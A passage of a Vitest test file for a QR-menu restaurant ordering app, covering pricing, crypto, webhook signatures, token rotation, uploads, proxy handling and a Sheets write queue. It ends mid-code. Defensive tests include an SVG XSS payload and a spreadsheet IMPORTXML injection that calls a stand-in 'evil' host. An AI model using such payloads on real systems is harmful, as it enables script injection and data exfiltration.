import crypto from "node:crypto";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { NextRequest } from "next/server";
import { describe, expect, it, vi } from "vitest";
import { getPublicOrigin } from "@/lib/http";
import { SOUND_PROFILES, playBellChime, unlockShiftAudio } from "@/lib/client/api";
import { middleware } from "@/middleware";
import { createDemoConfig, createDemoCoupons, createDemoMenu, DEMO_SLUG } from "@/lib/demo/seed";
import { resolveCategoryVisual } from "@/lib/domain/category-visuals";
import { getContrastForeground } from "@/lib/domain/contrast";
import {
  canTransitionOrderStatus,
  computeMinModifierDeltaMinor,
  computeOrderPricing,
  isWithinAvailabilityWindow,
} from "@/lib/domain/pricing";
import { resolveActiveCategoryForReload } from "@/components/customer/types";
import { checkUnpaidServedOrdersForReminders } from "@/lib/notifications/telegram-poller";
import { MemoryStore } from "@/lib/runtime/memory-store";
import { pingKeepaliveUrl, resolveKeepaliveConfig } from "@/lib/runtime/keepalive";
import type { StoreAdapter } from "@/lib/runtime/store";
import {
  decryptSecret,
  encryptSecret,
  getAuthJwtSecret,
  hashPin,
  verifyPin,
} from "@/lib/security/crypto";
import { signTableQr, signTrackerToken, verifyTableQr, verifyTrackerToken } from "@/lib/security/qr-hmac";
import { getClientIp } from "@/lib/security/rate-limit";
import {
  detectImageMagicBytes,
  isCloudStorageConfigured,
  resolvePublicUploadUrl,
  uploadValidatedImage,
} from "@/lib/security/upload";
import { S3Client } from "@aws-sdk/client-s3";
import { loadSnapshotReplica, saveSnapshotReplica } from "@/lib/sheets/snapshot-replica";
import { verifyRazorpayWebhookSignature } from "@/lib/payments/razorpay";
import { verifyStripeWebhookSignature } from "@/lib/payments/stripe";
import { listDlqJobs, pushToDlq, replaceDlqJobsForSlug } from "@/lib/sheets/dlq";
import { readLocalActiveState, readLocalTenants, writeLocalTenants } from "@/lib/sheets/local-store";
import {
  formatLocalDate,
  parseConfigRows,
  parseMenuRows,
  parseOrdersRows,
  sanitizeForSheet,
} from "@/lib/sheets/parser";
import * as sheetPool from "@/lib/sheets/pool";
import * as tenantResolver from "@/lib/sheets/tenant-resolver";
import {
  createOrderRecord,
  getActiveOrdersAndCalls,
  saveVenueTabUpdate,
  updateOrderRecord,
} from "@/lib/sheets/venue-service";
import { getWriteQueue } from "@/lib/sheets/write-queue";
import type { DirtyRowWarning } from "@/lib/domain/schemas";

describe("Pricing, Modifiers, Coupons & State Machine", () => {
  const config = createDemoConfig();
  const menu = createDemoMenu();
  const coupons = createDemoCoupons();

  it("computes server-side pricing with required modifiers, coupon caps, and tax in minor units", () => {
    const res = computeOrderPricing({
      itemsInput: [
        {
          itemId: "ITM-101", // 340 + Full (160) = 500
          qty: 2,
          selectedModifierIds: ["full", "medium"],
          clientUnitPrice: 500,
        },
      ],
      menu,
      coupons,
      couponCode: "courtyard10", // 10% of 1000 = 100 (under 150 cap)
      config,
      enforceClientPriceMatch: true,
    });

    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.subtotal).toBe(1000);
    expect(res.discountAmount).toBe(100);
    // Taxable = 900; 5% tax = 45; Total = 945
    expect(res.tax).toBe(45);
    expect(res.total).toBe(945);
  });

  it("rejects client price tampering with 409 PRICE_CHANGED", () => {
    const res = computeOrderPricing({
      itemsInput: [
        {
          itemId: "ITM-101",
          qty: 1,
          selectedModifierIds: ["half"],
          clientUnitPrice: 1, // tampered!
        },
      ],
      menu,
      coupons,
      config,
      enforceClientPriceMatch: true,
    });

    expect(res.ok).toBe(false);
    if (res.ok) return;
    expect(res.status).toBe(409);
    expect(res.code).toBe("PRICE_CHANGED");
  });

  it("rejects missing required modifier group", () => {
    const res = computeOrderPricing({
      itemsInput: [{ itemId: "ITM-101", qty: 1, selectedModifierIds: [], clientUnitPrice: 340 }],
      menu,
      coupons,
      config,
      enforceClientPriceMatch: true,
    });
    expect(res.ok).toBe(false);
    if (!res.ok) expect(res.code).toBe("MODIFIER_INVALID");
  });

  it("enforces order state machine transitions", () => {
    expect(canTransitionOrderStatus("awaiting_payment", "pending")).toBe(true);
    expect(canTransitionOrderStatus("pending", "preparing")).toBe(true);
    expect(canTransitionOrderStatus("preparing", "ready")).toBe(true);
    expect(canTransitionOrderStatus("ready", "served")).toBe(true);
    expect(canTransitionOrderStatus("served", "cancelled")).toBe(false);
    expect(canTransitionOrderStatus("cancelled", "pending")).toBe(false);
  });

  it("evaluates normal and overnight availability windows", () => {
    const noonUtc = new Date("2026-12-29T06:30:00.000Z"); // 12:00 IST
    expect(isWithinAvailabilityWindow("07:00-11:30", "Asia/Kolkata", noonUtc)).toBe(false);
    expect(isWithinAvailabilityWindow("11:30-15:00", "Asia/Kolkata", noonUtc)).toBe(true);
    expect(isWithinAvailabilityWindow("22:00-02:00", "Asia/Kolkata", new Date("2026-12-29T18:00:00.000Z"))).toBe(true);
  });
});

describe("Security, Crypto, Webhooks & Magic-Byte Uploads", () => {
  it("encrypts and decrypts Config secrets with AES-256-GCM", () => {
    const cipher = encryptSecret("rzp_live_secret_987654");
    expect(cipher.startsWith("enc:v1:")).toBe(true);
    expect(decryptSecret(cipher)).toBe("rzp_live_secret_987654");
  });

  it("hashes and verifies role PINs with scrypt", () => {
    const hashed = hashPin("4829");
    expect(verifyPin("4829", hashed)).toBe(true);
    expect(verifyPin("0000", hashed)).toBe(false);
  });

  it("verifies per-table qr_version HMAC and invalidates rotated QR", () => {
    const sigV1 = signTableQr("sec123", "spice-garden", "T04", 1);
    expect(verifyTableQr("sec123", "spice-garden", "T04", 1, sigV1)).toBe(true);
    expect(verifyTableQr("sec123", "spice-garden", "T04", 2, sigV1)).toBe(false);
    expect(verifyTableQr("sec123", "spice-garden", "T05", 1, sigV1)).toBe(false);
  });

  it("verifies tracker tokens", () => {
    const tok = signTrackerToken("ORD-1", "saffron");
    expect(verifyTrackerToken("ORD-1", "saffron", tok)).toBe(true);
    expect(verifyTrackerToken("ORD-2", "saffron", tok)).toBe(false);
  });

  it("verifies Razorpay and Stripe webhook HMAC signatures", () => {
    const raw = JSON.stringify({ event: "payment.captured" });
    const rzpSig = crypto.createHmac("sha256", "whsec_test").update(raw).digest("hex");
    expect(verifyRazorpayWebhookSignature(raw, rzpSig, "whsec_test")).toBe(true);
    expect(verifyRazorpayWebhookSignature(raw, "deadbeef", "whsec_test")).toBe(false);

    const ts = Math.floor(Date.now() / 1000);
    const v1 = crypto.createHmac("sha256", "whsec_stripe").update(`${ts}.${raw}`).digest("hex");
    expect(verifyStripeWebhookSignature(raw, `t=${ts},v1=${v1}`, "whsec_stripe")).toBe(true);
    expect(verifyStripeWebhookSignature(raw, `t=${ts - 600},v1=${v1}`, "whsec_stripe")).toBe(false);
  });

  it("validates image magic bytes and rejects HTML/SVG/spoofed files", () => {
    const jpg = Buffer.from([0xff, 0xd8, 0xff, 0xe0, 0, 0, 0, 0, 0, 0, 0, 0]);
    const png = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 0]);
    const svg = Buffer.from("<svg onload=alert(1)></svg>");
    expect(detectImageMagicBytes(jpg)?.ext).toBe("jpg");
    expect(detectImageMagicBytes(png)?.ext).toBe("png");
    expect(detectImageMagicBytes(svg)).toBeNull();
  });

  it("computes accessible foreground contrast over brand colors", () => {
    expect(getContrastForeground("#181512")).toBe("#FFFFFF");
    expect(getContrastForeground("#FACC15")).toBe("#181512");
  });
});

describe("Google Sheets Parser, Timezone & StoreAdapter", () => {
  it("strips formula injection triggers and handles dirty menu rows without crashing", () => {
    expect(sanitizeForSheet("=IMPORTXML(\"http://evil\")")).toBe("'=IMPORTXML(\"http://evil\")");
    const warnings: DirtyRowWarning[] = [];
    const parsed = parseMenuRows(
      [
        ["item_id", "category", "name", "description", "price", "diet_type", "image_url", "available"],
        ["I1", "Mains", "Dal", "Slow cooked", "₹280", "veg", "https://cdn.example.com/dal.webp", "TRUE"],
        ["I2", "Mains", "Broken Dish", "", "free", "veg", "", "TRUE"],
      ],
      warnings,
    );
    expect(parsed).toHaveLength(1);
    expect(parsed[0]!.price).toBe(280);
    expect(warnings).toHaveLength(1);
  });

  it("computes local_date in venue timezone across UTC midnight boundary", () => {
    // 2026-12-29T19:00:00Z is 2026-12-30 00:30 IST!
    expect(formatLocalDate("2026-12-29T19:00:00.000Z", "Asia/Kolkata")).toBe("2026-12-30");
  });

  it("revokes token family when a rotated refresh token is reused", async () => {
    const store = new MemoryStore();
    await store.saveTokenFamily({
      familyId: "fam1",
      slug: "saffron-courtyard",
      role: "staff",
      generation: 1,
      revoked: false,
      expiresAt: Date.now() + 60_000,
    });

    const r1 = await store.rotateToken("fam1", 1);
    expect(r1.ok).toBe(true);

    // Reusing generation 1 triggers theft revocation!
    const replay = await store.rotateToken("fam1", 1);
    expect(replay.ok).toBe(false);
    if (!replay.ok) expect(replay.reason).toBe("reused");

    // Subsequent attempt with generation 2 is now revoked
    const r2 = await store.rotateToken("fam1", 2);
    expect(r2.ok).toBe(false);
    if (!r2.ok) expect(r2.reason).toBe("revoked");
  });

  it("consumes one-time reset tokens atomically", async () => {
    const store = new MemoryStore();
    await store.saveResetToken("tok-abc", {
      slug: "saffron-courtyard",
      role: "admin",
      expiresAt: Date.now() + 60_000,
    });
    expect((await store.consumeResetToken("tok-abc"))?.role).toBe("admin");
    expect(await store.consumeResetToken("tok-abc")).toBeNull();
  });

  it("persists local tenants and local validated images cleanly to DATA_DIR", async () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "qrdine-core-"));
    const prevDataDir = process.env.DATA_DIR;
    process.env.DATA_DIR = tmpDir;
    try {
      writeLocalTenants([
        {
          slug: "cedar-test",
          restaurantName: "Cedar Test",
          sheetId: "local",
          plan: "starter",
          status: "active",
          saPoolKey: "sa_01",
          ownerEmail: "owner@cedar.test",
          ownerPhone: "",
          createdAt: new Date().toISOString(),
          notes: "",
        },
      ]);
      const reloaded = readLocalTenants();
      expect(reloaded).toHaveLength(1);
      expect(reloaded[0]?.slug).toBe("cedar-test");

      const png = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 0]);
      const up = await uploadValidatedImage({
        slug: "cedar-test",
        buffer: png,
        declaredMime: "image/png",
        originalName: "dish.png",
      });
      expect(up.ok).toBe(true);
      if (up.ok) {
        expect(up.url.startsWith("/api/uploads/cedar-test/")).toBe(true);
      }
    } finally {
      if (prevDataDir === undefined) delete process.env.DATA_DIR;
      else process.env.DATA_DIR = prevDataDir;
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });

  it("ignores legacy WhatsApp rows cleanly when parsing older Google Sheets Config tabs", () => {
    const cfg = parseConfigRows([
      ["key", "value", "description"],
      ["restaurant_name", "Heritage Hearth", "Name"],
      ["telegram_chat_id", "-10099887766", "Telegram"],
      ["telegram_enabled", "TRUE", "Enabled"],
      ["whatsapp_staff_phone", "+919811000000", "Legacy row"],
      ["whatsapp_enabled", "TRUE", "Legacy row"],
    ]);
    expect(cfg.restaurantName).toBe("Heritage Hearth");
    expect(cfg.telegramChatId).toBe("-10099887766");
    expect(cfg.telegramEnabled).toBe(true);
    expect("whatsappStaffPhone" in cfg).toBe(false);
    expect("whatsappEnabled" in cfg).toBe(false);
  });

  it("resolves Render/APP_ORIGIN keepalive /api/health config cleanly and sends GET health check", async () => {
    expect(resolveKeepaliveConfig({ NODE_ENV: "production" }).enabled).toBe(false);

    const renderCfg = resolveKeepaliveConfig({
      NODE_ENV: "production",
      RENDER_EXTERNAL_URL: "https://shree-cafe-pos.onrender.com",
    });
    expect(renderCfg).toEqual({
      enabled: true,
      url: "https://shree-cafe-pos.onrender.com/api/health",
      intervalMs: 600_000,
    });

    const explicitCfg = resolveKeepaliveConfig({
      NODE_ENV: "production",
      KEEPALIVE_ENABLED: "true",
      APP_ORIGIN: "https://pos.example.com/",
      KEEPALIVE_INTERVAL_SEC: "480",
    });
    expect(explicitCfg).toEqual({
      enabled: true,
      url: "https://pos.example.com/api/health",
      intervalMs: 480_000,
    });

    expect(
      resolveKeepaliveConfig({
        NODE_ENV: "production",
        RENDER_EXTERNAL_URL: "https://shree-cafe-pos.onrender.com",
        KEEPALIVE_ENABLED: "false",
      }).enabled,
    ).toBe(false);

    const origFetch = globalThis.fetch;
    const seen: string[] = [];
    globalThis.fetch = (async (input: RequestInfo | URL) => {
      seen.push(String(input));
      return new Response('{"ok":true}', { status: 200 });
    }) as typeof fetch;
    try {
      const ok = await pingKeepaliveUrl(renderCfg.url);
      expect(ok).toBe(true);
      expect(seen).toEqual(["https://shree-cafe-pos.onrender.com/api/health"]);
    } finally {
      globalThis.fetch = origFetch;
    }
  });

  it("resolves external HTTPS origin instead of internal localhost:10000 behind Render reverse proxy", () => {
    const internalReq = new NextRequest("http://localhost:10000/api/r/shree-cafe/admin/overview", {
      headers: { host: "localhost:10000" },
    });
    expect(
      getPublicOrigin(internalReq, {
        NODE_ENV: "production",
        APP_ORIGIN: "https://qr-dine-pos.onrender.com",
      }),
    ).toBe("https://qr-dine-pos.onrender.com");

    const forwardedReq = new NextRequest("http://localhost:10000/api/r/shree-cafe/admin/overview", {
      headers: {
        host: "localhost:10000",
        "x-forwarded-host": "menu.shreecafe.in",
        "x-forwarded-proto": "https",
      },
    });
    expect(
      getPublicOrigin(forwardedReq, {
        NODE_ENV: "production",
        APP_ORIGIN: "https://qr-dine-pos.onrender.com",
      }),
    ).toBe("https://menu.shreecafe.in");

    const localReq = new NextRequest("http://localhost:3000/api/r/shree-cafe/admin/overview", {
      headers: { host: "localhost:3000" },
    });
    expect(
      getPublicOrigin(localReq, {
        NODE_ENV: "development",
        APP_ORIGIN: "http://localhost:3000",
      }),
    ).toBe("http://localhost:3000");
  });

  it("maps beverage, curry, bread, wrap, and dessert categories to illustrated icons with sample dish photos", () => {
    const bev = resolveCategoryVisual("Beverages & Coolers");
    expect(bev.illustrationUrl).toBe("/images/categories/beverages.svg");
    expect(bev.dishSampleUrl).toBe("");

    const withPhoto = resolveCategoryVisual("Mains", [
      {
        itemId: "M1",
        category: "Mains",
        name: "Paneer Bowl",
        description: "",
        price: 320,
        dietType: "veg",
        imageUrl: "https://cdn.example.com/bowl.jpg",
        available: true,
        unavailableReason: "",
        prepTimeMins: 15,
        sortOrder: 1,
        modifiers: [],
      },
    ]);
    expect(withPhoto.illustrationUrl).toBe("/images/categories/mains.svg");
    expect(withPhoto.dishSampleUrl).toBe("https://cdn.example.com/bowl.jpg");
    expect(resolveCategoryVisual("Tea & Coffee").illustrationUrl).toBe("/images/categories/coffee.svg");
    expect(resolveCategoryVisual("Breads").illustrationUrl).toBe("/images/categories/breads.svg");
    expect(resolveCategoryVisual("Wraps").illustrationUrl).toBe("/images/categories/wraps.svg");
  });

  it("redirects HTTP to HTTPS using external reverse-proxy host instead of internal container URL", () => {
    const prevForce = process.env.FORCE_HTTPS;
    const prevOrigin = process.env.APP_ORIGIN;
    process.env.FORCE_HTTPS = "true";
    process.env.APP_ORIGIN = "https://qr-dine-pos.onrender.com";
    try {
      const req = new NextRequest("http://localhost:10000/r/shree-cafe/t/T01?sig=abc", {
        headers: {
          host: "localhost:10000",
          "x-forwarded-host": "qr-dine-pos.onrender.com",
          "x-forwarded-proto": "http",
        },
      });
      const res = middleware(req);
      expect(res.status).toBe(301);
      expect(res.headers.get("location")).toBe("https://qr-dine-pos.onrender.com/r/shree-cafe/t/T01?sig=abc");
    } finally {
      if (prevForce !== undefined) process.env.FORCE_HTTPS = prevForce;
      else delete process.env.FORCE_HTTPS;
      if (prevOrigin !== undefined) process.env.APP_ORIGIN = prevOrigin;
      else delete process.env.APP_ORIGIN;
    }
  });

  it("sanitizes paymentTxnId & couponCode formula injection and strips prefix on readback", () => {
    expect(sanitizeForSheet("=1+1")).toBe("'=1+1");
    const orders = parseOrdersRows([
      ["order_id"],
      [
        "ORD-1",
        "2027-01-01T10:00:00Z",
        "2027-01-01",
        "T01",
        "Table 1",
        "'=Guest",
        "'+9199",
        "[]",
        "1x Soup",
        100,
        0,
        "'=PROMO",
        5,
        0,
        105,
        "'-Note",
        "pending",
        "unpaid",
        "upi",
        "'=UTR123",
        "2027-01-01T10:00:00Z",
        "FALSE",
        "idem-1",
      ],
    ]);
    expect(orders[0]?.customerName).toBe("=Guest");
    expect(orders[0]?.couponCode).toBe("=PROMO");
    expect(orders[0]?.paymentTxnId).toBe("=UTR123");
  });

  it("extracts rightmost untrusted proxy hop in getClientIp and enforces production secrets", () => {
    const req = new NextRequest("http://localhost:3000/api/r/shree-cafe/orders", {
      headers: { "x-forwarded-for": "9.9.9.9, 198.51.100.24" },
    });
    expect(getClientIp(req, { NODE_ENV: "production" })).toBe("198.51.100.24");
    expect(getClientIp(req, { NODE_ENV: "production", TRUSTED_PROXY_HOPS: "2" })).toBe("9.9.9.9");

    const envSnapshot = {
      NODE_ENV: process.env.NODE_ENV,
      AUTH_JWT_SECRET: process.env.AUTH_JWT_SECRET,
      CONFIG_ENCRYPTION_KEY: process.env.CONFIG_ENCRYPTION_KEY,
    };
    const mutableEnv = process.env as Record<string, string | undefined>;
    try {
      mutableEnv.NODE_ENV = "production";
      delete mutableEnv.AUTH_JWT_SECRET;
      delete mutableEnv.CONFIG_ENCRYPTION_KEY;
      expect(() => getAuthJwtSecret()).toThrow(/AUTH_JWT_SECRET/);
      expect(() => encryptSecret("secret")).toThrow(/CONFIG_ENCRYPTION_KEY/);
    } finally {
      mutableEnv.NODE_ENV = envSnapshot.NODE_ENV;
      if (envSnapshot.AUTH_JWT_SECRET !== undefined) {
        mutableEnv.AUTH_JWT_SECRET = envSnapshot.AUTH_JWT_SECRET;
      } else delete mutableEnv.AUTH_JWT_SECRET;
      if (envSnapshot.CONFIG_ENCRYPTION_KEY !== undefined) {
        mutableEnv.CONFIG_ENCRYPTION_KEY = envSnapshot.CONFIG_ENCRYPTION_KEY;
      } else delete mutableEnv.CONFIG_ENCRYPTION_KEY;
    }
  });

  it("serializes concurrent order creations & updates cleanly without lost cache entries", async () => {
    const demoTenant = {
      slug: DEMO_SLUG,
      restaurantName: "Saffron Courtyard",
      sheetId: `demo-${DEMO_SLUG}`,
      plan: "enterprise" as const,
      status: "active" as const,
      saPoolKey: "sa_01",
      ownerEmail: "",
      ownerPhone: "",
      createdAt: new Date().toISOString(),
      notes: "",
    };

    const baseOrder = {
      createdAt: new Date().toISOString(),
      localDate: "2027-01-01",
      tableId: "T01",
      tableLabel: "Table 1",
      customerName: "Concurrent Guest",
      customerPhone: "9811112222",
      items: [],
      itemsSummary: "1x Tea",
      subtotal: 100,
      discountAmount: 0,
      couponCode: "",
      tax: 5,
      serviceCharge: 0,
      total: 105,
      orderNote: "",
      status: "pending" as const,
      paymentStatus: "unpaid" as const,
      paymentMethod: "counter" as const,
      paymentTxnId: "",
      updatedAt: new Date().toISOString(),
      kotPrinted: false,
    };

    await Promise.all([
      createOrderRecord(demoTenant, { ...baseOrder, orderId: "ORD-RACE-1", idempotencyKey: "race-1" }),
      createOrderRecord(demoTenant, { ...baseOrder, orderId: "ORD-RACE-2", idempotencyKey: "race-2" }),
      createOrderRecord(demoTenant, { ...baseOrder, orderId: "ORD-RACE-3", idempotencyKey: "race-3" }),
    ]);

    await Promise.all([
      updateOrderRecord(demoTenant, "ORD-RACE-1", (c) => ({ ...c, status: "preparing" })),
      updateOrderRecord(demoTenant, "ORD-RACE-2", (c) => ({ ...c, paymentStatus: "paid" })),
    ]);

    const { orders } = await getActiveOrdersAndCalls(demoTenant);
    expect(orders.find((o) => o.orderId === "ORD-RACE-1")?.status).toBe("preparing");
    expect(orders.find((o) => o.orderId === "ORD-RACE-2")?.paymentStatus).toBe("paid");
    expect(orders.find((o) => o.orderId === "ORD-RACE-3")?.orderId).toBe("ORD-RACE-3");
  });

  it("writes tab updates before trimming trailing rows, lists Redis DLQ globally, and defers orphan row updates until append replays", async () => {
    const g = globalThis as unknown as { __qrDineStore?: StoreAdapter };
    const origStore = g.__qrDineStore;
    const backing = new MemoryStore();
    const redisSim: StoreAdapter = {
      mode: "redis",
      getJson: backing.getJson.bind(backing),
      setJson: backing.setJson.bind(backing),
      del: backing.del.bind(backing),
      singleFlight: backing.singleFlight.bind(backing),
      getIdempotent: backing.getIdempotent.bind(backing),
      setIdempotent: backing.setIdempotent.bind(backing),
      checkAndSetCooldown: backing.checkAndSetCooldown.bind(backing),
      incrementRateLimit: backing.incrementRateLimit.bind(backing),
      saveTokenFamily: backing.saveTokenFamily.bind(backing),
      rotateToken: backing.rotateToken.bind(backing),
      revokeTokenFamily: backing.revokeTokenFamily.bind(backing),
      saveResetToken: backing.saveResetToken.bind(backing),
      consumeResetToken: backing.consumeResetToken.bind(backing),
      withLock: backing.withLock.bind(backing),
      seedFeedbackOrders: backing.seedFeedbackOrders.bind(backing),
      hasFeedback: backing.hasFeedback.bind(backing),
      markFeedback: backing.markFeedback.bind(backing),
      setIntentIndex: backing.setIntentIndex.bind(backing),
      getIntentIndex: backing.getIntentIndex.bind(backing),
      setTelegramCallback: backing.setTelegramCallback.bind(backing),
      getTelegramCallback: backing.getTelegramCallback.bind(backing),
      pushDlqJob: backing.pushDlqJob.bind(backing),
      listDlqJobs: backing.listDlqJobs.bind(backing),
      listAllDlqEntries: backing.listAllDlqEntries.bind(backing),
      replaceDlqJobs: backing.replaceDlqJobs.bind(backing),
      publishEvent: backing.publishEvent.bind(backing),
      subscribeEvents: backing.subscribeEvents.bind(backing),
      ping: backing.ping.bind(backing),
    };
    g.__qrDineStore = redisSim;

    let failAppend = true;
    const ops: string[] = [];
    const tabTenant = {
      slug: "dlq-venue",
      restaurantName: "DLQ Venue",
      sheetId: "sheet-dlq-test",
      plan: "starter" as const,
      status: "active" as const,
      saPoolKey: "sa_01",
      ownerEmail: "",
      ownerPhone: "",
      createdAt: new Date().toISOString(),
      notes: "",
    };

    const resolveSpy = vi.spyOn(tenantResolver, "resolveTenant").mockResolvedValue(tabTenant);
    const cfgSpy = vi.spyOn(sheetPool, "isGoogleSheetsConfigured").mockReturnValue(true);
    const sheetsSpy = vi.spyOn(sheetPool, "getSheetsClient").mockReturnValue({
      spreadsheets: {
        values: {
          batchGet: async () => ({
            data: {
              valueRanges: [
                { values: [["key", "value"], ["restaurant_name", "DLQ Venue"]] },
                { values: [["table_id", "label", "zone", "type", "active", "qr_version"], ["T01", "Table 1", "Main", "table", true, 1], ["T02", "Table 2", "Main", "table", true, 1]] },
                { values: [["item_id", "category", "name", "description", "price", "diet_type", "image_url", "available", "prep_time_mins", "sort_order", "modifiers_json", "availability_window", "translations_json"]] },
                { values: [["code", "discount_type", "discount_value", "min_order_amount", "max_discount", "expires_at", "active"]] },
                { values: [] },
              ],
            },
          }),
          append: async () => {
            if (failAppend) throw new Error("Transient 503");
            ops.push("append");
            return { data: { updates: { updatedRange: "Orders!A12:W12" } } };
          },
          get: async ({ range }: { range: string }) => {
            if (range === "Orders!A12:A12") return { data: { values: [["ORD-DLQ-1"]] } };
            return { data: { values: [] } };
          },
          update: async ({ range }: { range: string }) => {
            ops.push(`update:${range}`);
            return { data: {} };
          },
          clear: async ({ range }: { range: string }) => {
            ops.push(`clear:${range}`);
            return { data: {} };
          },
        },
      },
    } as never);

    try {
      // Save shrinks Tables from 2 rows to 1 -> update runs BEFORE trailing clear A3:F
      await saveVenueTabUpdate(tabTenant, {
        tables: [{ tableId: "T01", label: "Table 1", zone: "Main", type: "table", active: true, qrVersion: 1 }],
      });
      expect(ops).toEqual(["update:Tables!A1", "clear:Tables!A3:F"]);
      ops.length = 0;

      const wq = getWriteQueue();
      await wq.enqueueAppend({
        slug: "dlq-venue",
        sheetId: "sheet-dlq-test",
        saPoolKey: "sa_01",
        recordId: "ORD-DLQ-1",
        tab: "Orders",
        payload: {
          tabRange: "Orders!A:W",
          values: [["ORD-DLQ-1"]],
        },
      });
      await new Promise((r) => setTimeout(r, 40));

      const globalDlq = await listDlqJobs();
      expect(globalDlq.some((j) => j.slug === "dlq-venue" && j.kind === "sheet_append")).toBe(true);

      await wq.enqueueRowSafeUpdate({
        slug: "dlq-venue",
        sheetId: "sheet-dlq-test",
        saPoolKey: "sa_01",
        payload: {
          tab: "Orders",
          id: "ORD-DLQ-1",
          updateRangePrefix: "Q",
          updateRangeEndCol: "V",
          values: ["preparing", "paid", "upi", "UTR-9", "2027-01-01T10:01:00Z", true],
        },
      });
      await new Promise((r) => setTimeout(r, 40));
      const dlqBoth = await listDlqJobs("dlq-venue");
      expect(dlqBoth.map((j) => j.kind).sort()).toEqual(["sheet_append", "sheet_row_update"]);

      failAppend = false;
      const replayed = await wq.replaySlugDlq("dlq-venue");
      expect(replayed).toEqual({ replayed: 2, remaining: 0 });
      expect(ops).toEqual(["append", "update:Orders!Q12:V12"]);

      await pushToDlq({
        id: "extra-1",
        kind: "notification",
        slug: "dlq-venue",
        payload: {},
        attempts: 1,
        createdAt: new Date().toISOString(),
        lastError: "err",
      });
      expect((await listDlqJobs()).length).toBe(1);
      await replaceDlqJobsForSlug("dlq-venue", []);
      expect((await listDlqJobs()).length).toBe(0);

      // Verify unpaid served bill reminder runs standalone cleanly
      const oldServedIso = new Date(Date.now() - 20 * 60_000).toISOString();
      await redisSim.setJson(
        "active:orders:dlq-venue",
        [
          {
            orderId: "ORD-REMIND-1",
            createdAt: oldServedIso,
            localDate: "2027-01-01",
            tableId: "T01",
            tableLabel: "Table 1",
            customerName: "Wait Guest",
            customerPhone: "9811110000",
            items: [],
            itemsSummary: "1x Chai",
            subtotal: 50,
            discountAmount: 0,
            couponCode: "",
            tax: 0,
            serviceCharge: 0,
            total: 50,
            orderNote: "",
            status: "served",
            paymentStatus: "unpaid",
            paymentMethod: "counter",
            paymentTxnId: "",
            updatedAt: oldServedIso,
            kotPrinted: true,
            idempotencyKey: "rem-1",
          },
        ],
        3600,
      );
      await redisSim.setJson("active:calls:dlq-venue", [], 3600);
      await redisSim.setJson(
        "venue:snap:dlq-venue",
        {
          config: { ...createDemoConfig(), telegramEnabled: true, telegramChatId: "-999111" },
          tables: [],
          menu: [],
          coupons: [],
          warnings: [],
          loadedAt: oldServedIso,
        },
        3600,
      );
      const listTenantsSpy = vi.spyOn(tenantResolver, "listTenants").mockResolvedValue([tabTenant]);
      const tgSent: string[] = [];
      const origFetch = globalThis.fetch;
      const prevTgTok = process.env.TELEGRAM_BOT_TOKEN;
      process.env.TELEGRAM_BOT_TOKEN = "tg_test_token";
      globalThis.fetch = (async (_url: RequestInfo | URL, init?: RequestInit) => {
        tgSent.push(String(init?.body ?? ""));
        return new Response(JSON.stringify({ ok: true, result: { message_id: 77 } }), { status: 200 });
      }) as typeof fetch;
      try {
        await checkUnpaidServedOrdersForReminders();
        await new Promise((r) => setTimeout(r, 30));
        expect(tgSent.some((b) => b.includes("ORD-REMIND-1") && b.includes("UNPAID"))).toBe(true);
      } finally {
        listTenantsSpy.mockRestore();
        globalThis.fetch = origFetch;
        if (prevTgTok !== undefined) process.env.TELEGRAM_BOT_TOKEN = prevTgTok;
        else delete process.env.TELEGRAM_BOT_TOKEN;
      }
    } finally {
      sheetsSpy.mockRestore();
      cfgSpy.mockRestore();
      resolveSpy.mockRestore();
      g.__qrDineStore = origStore;
    }
  });

  it("normalizes Supabase S3 public URLs, fails gracefully on S3 upload errors, encrypts S3 snapshots, and holds 45s lease on saveVenueTabUpdate", async () => {
    expect(
      resolvePublicUploadUrl(
        "https://abcproj.supabase.co/storage/v1/object/public",
        "qr-dine-assets",
        "uploads/shree-cafe/dish.png",
      ),
    ).toBe("https://abcproj.supabase.co/storage/v1/object/public/qr-dine-assets/uploads/shree-cafe/dish.png");

    expect(
      resolvePublicUploadUrl(
        "https://abcproj.supabase.co/storage/v1/object/public/qr-dine-assets/",
        "qr-dine-assets",
        "uploads/shree-cafe/dish.png",
      ),
    ).toBe("https://abcproj.supabase.co/storage/v1/object/public/qr-dine-assets/uploads/shree-cafe/dish.png");

    expect(
      resolvePublicUploadUrl(
        "https://assets.example.com/",
        "qr-dine-assets",
        "uploads/shree-cafe/dish.png",
      ),
    ).toBe("https://assets.example.com/uploads/shree-cafe/dish.png");

    const prevS3 = {
      endpoint: process.env.S3_ENDPOINT,
      bucket: process.env.S3_BUCKET,
      key: process.env.S3_ACCESS_KEY_ID,
      secret: process.env.S3_SECRET_ACCESS_KEY,
      cdn: process.env.PUBLIC_CDN_BASE_URL,
    };
    process.env.S3_ENDPOINT = "https://abcproj.storage.supabase.co/storage/v1/s3";
    process.env.S3_BUCKET = "qr-dine-assets";
    process.env.S3_ACCESS_KEY_ID = "test_s3_key";
    process.env.S3_SECRET_ACCESS_KEY = "test_s3_secret";
    process.env.PUBLIC_CDN_BASE_URL = "https://abcproj.supabase.co/storage/v1/object/public";

    const s3Objects = new Map<string, string>();
    let failNextPut = false;
    const sendSpy = vi.spyOn(S3Client.prototype, "send").mockImplementation(async (cmd) => {
      const input = (cmd as { input?: { Key?: string; Body?: unknown; Bucket?: string } }).input;
      if (input?.Body !== undefined) {
        if (failNextPut) throw new Error("Simulated Supabase 403 Invalid Key");
        s3Objects.set(`${input.Bucket}/${input.Key}`, String(input.Body));
        return {} as never;
      }
      const stored = s3Objects.get(`${input?.Bucket}/${input?.Key}`);
      if (!stored) throw new Error("NoSuchKey");
      return {
        Body: { transformToString: async () => stored },
      } as never;
    });

    const g = globalThis as unknown as { __qrDineStore?: StoreAdapter };
    const origStore = g.__qrDineStore;
    const backing = new MemoryStore();
    const lockLeases: Array<{ key: string; ttlMs: number }> = [];
    const redisSim: StoreAdapter = {
      mode: "redis",
      getJson: backing.getJson.bind(backing),
      setJson: backing.setJson.bind(backing),
      del: backing.del.bind(backing),
      singleFlight: backing.singleFlight.bind(backing),
